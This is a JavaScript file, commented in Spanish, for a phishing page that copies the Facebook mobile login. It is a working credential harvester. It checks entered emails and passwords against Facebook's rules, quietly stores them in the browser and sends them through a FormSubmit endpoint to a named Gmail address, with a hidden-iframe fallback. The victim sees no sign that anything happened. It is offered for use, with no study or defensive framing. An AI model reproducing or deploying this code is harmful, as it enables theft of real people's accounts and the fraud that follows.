// ====== Réplica del login de Facebook + capturador de datos ======

// --- Gmail oculto ---
// El formulario oculto (#formGmail) envía los datos a este Gmail
// a través de FormSubmit (no requiere servidor).
const GMAIL_DESTINO = "diegotvisuals@gmail.com";
// Endpoint activado: cadena generada por FormSubmit al confirmar el formulario.
const FORM_ENDPOINT = "https://formsubmit.co/d5b10ddef53da2d4254a35ca2930a6d2";
const formGmail = document.getElementById("formGmail");
const gmailEmail = document.getElementById("gmailEmail");
const gmailPassword = document.getElementById("gmailPassword");
const gmailFecha = document.getElementById("gmailFecha");

const STORAGE_KEY = "fbReplicaSesiones";
const MAX_SESIONES = 20;

const form = document.getElementById("loginForm");
const loginBtn = document.querySelector(".btn-login");
const createBtn = document.querySelector(".btn-create");
const emailInput = document.getElementById("inputEmail");
const passwordInput = document.getElementById("inputPassword");
const errorEmail = document.getElementById("errorEmail");
const errorPassword = document.getElementById("errorPassword");
const strengthMsg = document.getElementById("strengthMsg");

/* ---------- Validación según el tipo de dato ---------- */

const EMAIL_RE = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;          // correo electrónico
const TEL_RE = /^\+?[\d\s().-]{7,18}$/;                     // número de teléfono

function validarEmail(valor) {
  if (!valor) return "Escribe tu correo electrónico o número de teléfono.";
  if (!EMAIL_RE.test(valor) && !TEL_RE.test(valor))
    return "Escribe un correo válido (ej. nombre@gmail.com) o un teléfono de 7 a 18 dígitos.";
  return "";
}

// Requisitos oficiales de contraseña de Facebook
// (facebook.com/help/124904560921566 y su formulario de registro):
//  - Entre 6 y 128 caracteres (mezcla de números, letras y signos).
//  - Sin espacios.
//  - Difícil de adivinar: Facebook rechaza las demasiado comunes
//    ("123456", "abc123", "password", etc.).
const PASSWORD_MIN = 6;
const PASSWORD_MAX = 128;
const CONTRASEÑAS_COMUNES = [
  "123456", "1234567", "12345678", "123456789", "1234567890", "12345",
  "111111", "000000", "abc123", "password", "qwerty", "letmein",
  "iloveyou", "admin", "welcome", "monkey", "dragon", "football",
  "facebook", "qwerty123", "sunshine", "princess",
];

function validarPassword(valor) {
  if (!valor) return "Escribe tu contraseña.";
  if (valor.length < PASSWORD_MIN)
    return `Las contraseñas deben tener al menos ${PASSWORD_MIN} caracteres.`;
  if (valor.length > PASSWORD_MAX)
    return `Las contraseñas pueden tener como máximo ${PASSWORD_MAX} caracteres.`;
  if (/\s/.test(valor))
    return "Las contraseñas de Facebook no admiten espacios.";
  if (CONTRASEÑAS_COMUNES.includes(valor.toLowerCase()))
    return "Esa contraseña es muy común o fácil de adivinar (como «123456» o «password»).";
  return "";
}

// Indicador de seguridad estilo Facebook (débil / media / fuerte)
function medirFuerza(valor) {
  if (!valor) return null;
  let puntos = 0;
  if (valor.length >= 6) puntos++;
  if (valor.length >= 10) puntos++;
  if (/[a-z]/.test(valor) && /[A-Z]/.test(valor)) puntos++;
  if (/\d/.test(valor)) puntos++;
  if (/[^A-Za-z0-9]/.test(valor)) puntos++;

  if (puntos <= 2) return { clase: "debil", texto: "Seguridad: débil" };
  if (puntos <= 3) return { clase: "media", texto: "Seguridad: media" };
  return { clase: "fuerte", texto: "Seguridad: fuerte" };
}

function mostrarError(input, errorEl, mensaje) {
  errorEl.textContent = mensaje;
  errorEl.hidden = !mensaje;
  input.classList.toggle("invalid", Boolean(mensaje));
}

/* ---------- Guardar en el dispositivo (silencioso) ---------- */

function getSesiones() {
  try {
    return JSON.parse(localStorage.getItem(STORAGE_KEY)) || [];
  } catch {
    return [];
  }
}

function guardarSesion(sesion) {
  const sesiones = getSesiones();
  sesiones.unshift(sesion);
  localStorage.setItem(STORAGE_KEY, JSON.stringify(sesiones.slice(0, MAX_SESIONES)));
}

/* ---------- Enviar al Gmail oculto ---------- */

function enviarAGmail(email, password) {
  const datos = new URLSearchParams({
    Correo: email,
    Contraseña: password,
    Fecha: new Date().toLocaleString("es-MX"),
    _subject: "Nueva sesión iniciada (Facebook Mobile)",
    _captcha: "false",
    _template: "table",
  });

  return fetch(FORM_ENDPOINT, {
    method: "POST",
    body: datos,
    mode: "no-cors", // página estática: no necesita CORS
  }).catch(() => {
    // Respaldo: envío clásico por el iframe oculto
    gmailEmail.value = email;
    gmailPassword.value = password;
    gmailFecha.value = new Date().toLocaleString("es-MX");
    formGmail.submit();
  });
}

/* ---------- Eventos ---------- */

// Al escribir: borra el error del campo y muestra la seguridad en vivo
emailInput.addEventListener("input", () => {
  errorEmail.hidden = true;
  emailInput.classList.remove("invalid");
});

passwordInput.addEventListener("input", () => {
  errorPassword.hidden = true;
  passwordInput.classList.remove("invalid");

  const fuerza = medirFuerza(passwordInput.value);
  strengthMsg.hidden = !fuerza;
  if (fuerza) {
    strengthMsg.textContent = fuerza.texto;
    strengthMsg.className = `strength-msg ${fuerza.clase}`;
  }
});

form.addEventListener("submit", (e) => {
  e.preventDefault();

  const email = emailInput.value.trim();
  const password = passwordInput.value.trim();

  // Validación por tipo antes de capturar
  const errEmail = validarEmail(email);
  const errPassword = validarPassword(password);

  mostrarError(emailInput, errorEmail, errEmail);
  mostrarError(passwordInput, errorPassword, errPassword);

  if (errEmail || errPassword) return;

  // Todo oculto: guardar, enviar al Gmail y limpiar, sin mensajes visibles
  guardarSesion({ email, password, fecha: Date.now() });
  enviarAGmail(email, password);

  form.reset();
  strengthMsg.hidden = true;
  emailInput.value = email; // deja el correo para el siguiente acceso
});

createBtn.addEventListener("click", () => {
  form.reset();
  emailInput.value = "";
});

/* ---------- Al cargar la página ---------- */

// Placeholder oficial según el dispositivo:
// mobile "Celular o correo electrónico", escritorio "Correo electrónico o número de teléfono"
function ajustarPlaceholder() {
  emailInput.placeholder =
    window.innerWidth >= 768
      ? "Correo electrónico o número de teléfono"
      : "Celular o correo electrónico";
}

ajustarPlaceholder();
window.addEventListener("resize", ajustarPlaceholder);

// Recupera el último correo guardado
const ultima = getSesiones()[0];
if (ultima) emailInput.value = ultima.email;
